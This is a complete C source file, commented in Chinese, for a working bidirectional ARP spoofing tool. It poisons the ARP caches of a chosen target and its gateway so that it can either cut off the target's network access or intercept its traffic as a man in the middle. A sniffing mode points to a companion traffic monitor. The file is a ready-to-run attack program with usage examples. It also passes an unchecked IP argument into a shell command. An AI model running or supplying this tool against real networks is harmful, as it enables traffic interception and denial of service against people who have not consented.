#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <sys/ioctl.h>
#include <net/if.h>
#include <netinet/in.h>
#include <netinet/if_ether.h>
#include <arpa/inet.h>
#include <linux/if_packet.h>
#include <net/ethernet.h>
#include <signal.h>

// 全域變數用於信號處理
static volatile int keep_running = 1;
static int original_ip_forward = 0;

// ARP Header 結構
struct arp_header {
    unsigned short hardware_type;
    unsigned short protocol_type;
    unsigned char hardware_len;
    unsigned char protocol_len;
    unsigned short opcode;
    unsigned char sender_mac[6];
    unsigned char sender_ip[4];
    unsigned char target_mac[6];
    unsigned char target_ip[4];
};

// 信號處理函數
void signal_handler(int signum) {
    if (signum == SIGINT || signum == SIGTERM) {
        printf("\n\n正在停止攻擊並恢復設定...\n");
        keep_running = 0;
    }
}

// 取得本機 MAC 地址
int get_mac_address(const char *interface, unsigned char *mac) {
    struct ifreq ifr;
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    
    if (sock < 0) {
        perror("socket");
        return -1;
    }
    
    strncpy(ifr.ifr_name, interface, IFNAMSIZ - 1);
    
    if (ioctl(sock, SIOCGIFHWADDR, &ifr) < 0) {
        perror("ioctl");
        close(sock);
        return -1;
    }
    
    memcpy(mac, ifr.ifr_hwaddr.sa_data, 6);
    close(sock);
    return 0;
}

// 取得網路介面 index
int get_interface_index(const char *interface) {
    struct ifreq ifr;
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    
    if (sock < 0) {
        perror("socket");
        return -1;
    }
    
    strncpy(ifr.ifr_name, interface, IFNAMSIZ - 1);
    
    if (ioctl(sock, SIOCGIFINDEX, &ifr) < 0) {
        perror("ioctl");
        close(sock);
        return -1;
    }
    
    close(sock);
    return ifr.ifr_ifindex;
}

// 建立 ARP 封包
void create_arp_packet(unsigned char *packet, 
                       unsigned char *src_mac,
                       unsigned char *src_ip,
                       unsigned char *dst_mac,
                       unsigned char *dst_ip,
                       int is_reply) {
    struct ethhdr *eth = (struct ethhdr *)packet;
    struct arp_header *arp = (struct arp_header *)(packet + sizeof(struct ethhdr));
    
    // Ethernet header
    memcpy(eth->h_dest, dst_mac, 6);
    memcpy(eth->h_source, src_mac, 6);
    eth->h_proto = htons(ETH_P_ARP);
    
    // ARP header
    arp->hardware_type = htons(1);  // Ethernet
    arp->protocol_type = htons(ETH_P_IP);
    arp->hardware_len = 6;
    arp->protocol_len = 4;
    arp->opcode = htons(is_reply ? 2 : 1);  // 1: request, 2: reply
    
    memcpy(arp->sender_mac, src_mac, 6);
    memcpy(arp->sender_ip, src_ip, 4);
    memcpy(arp->target_mac, dst_mac, 6);
    memcpy(arp->target_ip, dst_ip, 4);
}

// 發送 ARP 欺騙封包
int send_arp_spoof(int sock, const char *interface,
                   unsigned char *attacker_mac,
                   const char *spoof_ip,
                   const char *target_ip,
                   unsigned char *target_mac) {
    unsigned char packet[42];
    struct sockaddr_ll sa;
    unsigned char spoof_ip_bytes[4];
    unsigned char target_ip_bytes[4];
    
    // 轉換 IP 地址
    inet_pton(AF_INET, spoof_ip, spoof_ip_bytes);
    inet_pton(AF_INET, target_ip, target_ip_bytes);
    
    // 建立 ARP reply 封包 (假裝我們是 spoof_ip)
    memset(packet, 0, sizeof(packet));
    create_arp_packet(packet, attacker_mac, spoof_ip_bytes,
                     target_mac, target_ip_bytes, 1);
    
    // 設定目標地址
    memset(&sa, 0, sizeof(sa));
    sa.sll_family = AF_PACKET;
    sa.sll_ifindex = get_interface_index(interface);
    sa.sll_halen = 6;
    memcpy(sa.sll_addr, target_mac, 6);
    
    // 發送封包
    if (sendto(sock, packet, sizeof(packet), 0,
               (struct sockaddr *)&sa, sizeof(sa)) < 0) {
        perror("sendto");
        return -1;
    }
    
    return 0;
}

// 解析 MAC 地址字串
int parse_mac(const char *mac_str, unsigned char *mac) {
    if (sscanf(mac_str, "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
               &mac[0], &mac[1], &mac[2], &mac[3], &mac[4], &mac[5]) != 6) {
        return -1;
    }
    return 0;
}

// 從 ARP 表中獲取 MAC 地址
int get_mac_from_arp(const char *ip, unsigned char *mac) {
    char cmd[256];
    FILE *fp;
    char line[256];
    
    // 先 ping 一次確保 ARP 表中有此項目
    snprintf(cmd, sizeof(cmd), "ping -c 1 -W 1 %s > /dev/null 2>&1", ip);
    system(cmd);
    
    // 從 ip neigh 讀取 MAC 地址
    snprintf(cmd, sizeof(cmd), "ip neigh show %s", ip);
    fp = popen(cmd, "r");
    if (fp == NULL) {
        return -1;
    }
    
    while (fgets(line, sizeof(line), fp) != NULL) {
        char mac_str[18];
        if (sscanf(line, "%*s %*s %*s lladdr %17s", mac_str) == 1) {
            if (parse_mac(mac_str, mac) == 0) {
                pclose(fp);
                return 0;
            }
        }
    }
    
    pclose(fp);
    return -1;
}

// 取得當前 IP 轉發狀態
int get_ip_forward_status() {
    FILE *fp = fopen("/proc/sys/net/ipv4/ip_forward", "r");
    int status = 0;
    
    if (fp != NULL) {
        fscanf(fp, "%d", &status);
        fclose(fp);
    }
    
    return status;
}

// 設定 IP 轉發
int set_ip_forward(int enable) {
    FILE *fp = fopen("/proc/sys/net/ipv4/ip_forward", "w");
    
    if (fp == NULL) {
        perror("無法開啟 /proc/sys/net/ipv4/ip_forward");
        return -1;
    }
    
    fprintf(fp, "%d\n", enable ? 1 : 0);
    fclose(fp);
    
    return 0;
}

// 發送 ARP 回復來恢復正確的 ARP 表
int restore_arp(int sock, const char *interface,
                const char *ip1, unsigned char *mac1,
                const char *ip2, unsigned char *mac2) {
    unsigned char packet[42];
    struct sockaddr_ll sa;
    unsigned char ip1_bytes[4];
    unsigned char ip2_bytes[4];
    
    inet_pton(AF_INET, ip1, ip1_bytes);
    inet_pton(AF_INET, ip2, ip2_bytes);
    
    // 發送正確的 ARP 資訊
    memset(packet, 0, sizeof(packet));
    create_arp_packet(packet, mac1, ip1_bytes, mac2, ip2_bytes, 1);
    
    memset(&sa, 0, sizeof(sa));
    sa.sll_family = AF_PACKET;
    sa.sll_ifindex = get_interface_index(interface);
    sa.sll_halen = 6;
    memcpy(sa.sll_addr, mac2, 6);
    
    sendto(sock, packet, sizeof(packet), 0,
           (struct sockaddr *)&sa, sizeof(sa));
    
    return 0;
}

int main(int argc, char *argv[]) {
    if (argc < 4 || argc > 5) {
        printf("使用方法: %s <interface> <gateway_ip> <target_ip> [target_mac]\n", argv[0]);
        printf("範例: %s eth0 192.168.0.1 192.168.0.137\n", argv[0]);
        printf("      %s eth0 192.168.0.1 192.168.0.137 aa:bb:cc:dd:ee:ff\n", argv[0]);
        printf("\n說明:\n");
        printf("  interface  - 網路介面名稱 (例如: eth0, wlan0)\n");
        printf("  gateway_ip - 閘道/路由器的 IP 地址\n");
        printf("  target_ip  - 目標裝置的 IP 地址\n");
        printf("  target_mac - 目標裝置的 MAC 地址 (選填,可自動獲取)\n");
        printf("\n注意: 需要 root 權限執行\n");
        return 1;
    }
    
    const char *interface = argv[1];
    const char *gateway_ip = argv[2];
    const char *target_ip = argv[3];
    const char *target_mac_str = (argc == 5) ? argv[4] : NULL;
    
    unsigned char attacker_mac[6];
    unsigned char target_mac[6];
    unsigned char gateway_mac[6];
    unsigned char target_mac_backup[6];
    unsigned char gateway_mac_backup[6];
    
    // 設定信號處理
    signal(SIGINT, signal_handler);
    signal(SIGTERM, signal_handler);
    
    // 檢查 root 權限
    if (geteuid() != 0) {
        fprintf(stderr, "錯誤: 此程式需要 root 權限執行\n");
        fprintf(stderr, "請使用: sudo %s ...\n", argv[0]);
        return 1;
    }
    
    // 取得攻擊者的 MAC 地址
    if (get_mac_address(interface, attacker_mac) < 0) {
        fprintf(stderr, "無法取得 %s 的 MAC 地址\n", interface);
        return 1;
    }
    
    // 取得或解析目標 MAC 地址
    if (target_mac_str != NULL) {
        if (parse_mac(target_mac_str, target_mac) < 0) {
            fprintf(stderr, "無效的 MAC 地址格式: %s\n", target_mac_str);
            fprintf(stderr, "正確格式: aa:bb:cc:dd:ee:ff\n");
            return 1;
        }
    } else {
        printf("正在自動獲取目標 MAC 地址...\n");
        if (get_mac_from_arp(target_ip, target_mac) < 0) {
            fprintf(stderr, "無法獲取 %s 的 MAC 地址\n", target_ip);
            fprintf(stderr, "請確認目標在線或手動指定 MAC 地址\n");
            return 1;
        }
    }
    
    // 取得閘道 MAC 地址
    printf("正在獲取閘道 MAC 地址...\n");
    if (get_mac_from_arp(gateway_ip, gateway_mac) < 0) {
        fprintf(stderr, "無法獲取閘道 %s 的 MAC 地址\n", gateway_ip);
        return 1;
    }
    
    // 備份原始 MAC 地址
    memcpy(target_mac_backup, target_mac, 6);
    memcpy(gateway_mac_backup, gateway_mac, 6);
    
    // 儲存原始 IP 轉發設定
    original_ip_forward = get_ip_forward_status();
    
    // 根據需求決定是否啟用 IP 轉發
    // 如果要監聽流量,需要啟用 IP 轉發
    // 如果要阻斷連線,需要禁用 IP 轉發
    printf("選擇模式:\n");
    printf("  1) 阻斷模式 - 完全切斷目標網路 (禁用 IP 轉發)\n");
    printf("  2) 監聽模式 - 監聽流量但不阻斷 (啟用 IP 轉發)\n");
    printf("請選擇 (1 或 2): ");
    
    int mode;
    if (scanf("%d", &mode) != 1 || (mode != 1 && mode != 2)) {
        printf("無效選擇,預設使用阻斷模式\n");
        mode = 1;
    }
    
    if (mode == 1) {
        printf("禁用 IP 轉發 (阻斷模式)...\n");
        set_ip_forward(0);
    } else {
        printf("啟用 IP 轉發 (監聽模式)...\n");
        set_ip_forward(1);
        printf("\n*** 監聽模式已啟用 ***\n");
        printf("請在另一個終端執行以下命令來監聽流量:\n");
        printf("  sudo ./traffic_monitor %s %s\n\n", interface, target_ip);
    }
    
    printf("\n=== ARP 欺騙攻擊程式 ===\n");
    printf("網路介面: %s\n", interface);
    printf("攻擊者 MAC: %02x:%02x:%02x:%02x:%02x:%02x\n",
           attacker_mac[0], attacker_mac[1], attacker_mac[2],
           attacker_mac[3], attacker_mac[4], attacker_mac[5]);
    printf("閘道 IP: %s\n", gateway_ip);
    printf("閘道 MAC: %02x:%02x:%02x:%02x:%02x:%02x\n",
           gateway_mac[0], gateway_mac[1], gateway_mac[2],
           gateway_mac[3], gateway_mac[4], gateway_mac[5]);
    printf("目標 IP: %s\n", target_ip);
    printf("目標 MAC: %02x:%02x:%02x:%02x:%02x:%02x\n",
           target_mac[0], target_mac[1], target_mac[2],
           target_mac[3], target_mac[4], target_mac[5]);
    printf("\n");
    
    // 建立 raw socket
    int sock = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
    if (sock < 0) {
        perror("socket");
        return 1;
    }
    
    printf("\n開始雙向 ARP 欺騙... (按 Ctrl+C 停止)\n");
    if (mode == 1) {
        printf("模式: 阻斷模式 - 目標將失去網路連線\n");
    } else {
        printf("模式: 監聽模式 - 目標可正常上網,流量可被監聽\n");
    }
    printf("\n");
    
    // 持續發送 ARP 欺騙封包
    int count = 0;
    while (keep_running) {
        // 告訴目標: 閘道的 MAC 是我們的 MAC (單向)
        if (send_arp_spoof(sock, interface, attacker_mac,
                          gateway_ip, target_ip, target_mac) < 0) {
            if (keep_running) {
                fprintf(stderr, "\n發送封包到目標失敗\n");
            }
            break;
        }
        
        // 告訴閘道: 目標的 MAC 是我們的 MAC (雙向)
        if (send_arp_spoof(sock, interface, attacker_mac,
                          target_ip, gateway_ip, gateway_mac) < 0) {
            if (keep_running) {
                fprintf(stderr, "\n發送封包到閘道失敗\n");
            }
            break;
        }
        
        count += 2;
        if (count % 10 == 0) {
            printf("已發送 %d 個 ARP 欺騙封包 (雙向)...\r", count);
            fflush(stdout);
        }
        
        sleep(2);  // 每 2 秒發送一次
    }
    
    // 恢復 ARP 表
    printf("\n\n正在恢復目標的 ARP 表...\n");
    for (int i = 0; i < 5; i++) {
        restore_arp(sock, interface, gateway_ip, gateway_mac_backup,
                   target_ip, target_mac_backup);
        restore_arp(sock, interface, target_ip, target_mac_backup,
                   gateway_ip, gateway_mac_backup);
        usleep(500000);  // 0.5 秒
    }
    
    // 恢復 IP 轉發設定
    printf("恢復 IP 轉發設定...\n");
    set_ip_forward(original_ip_forward);
    
    printf("完成! 目標裝置應該會在幾秒內恢復網路連線。\n");
    
    close(sock);
    return 0;
}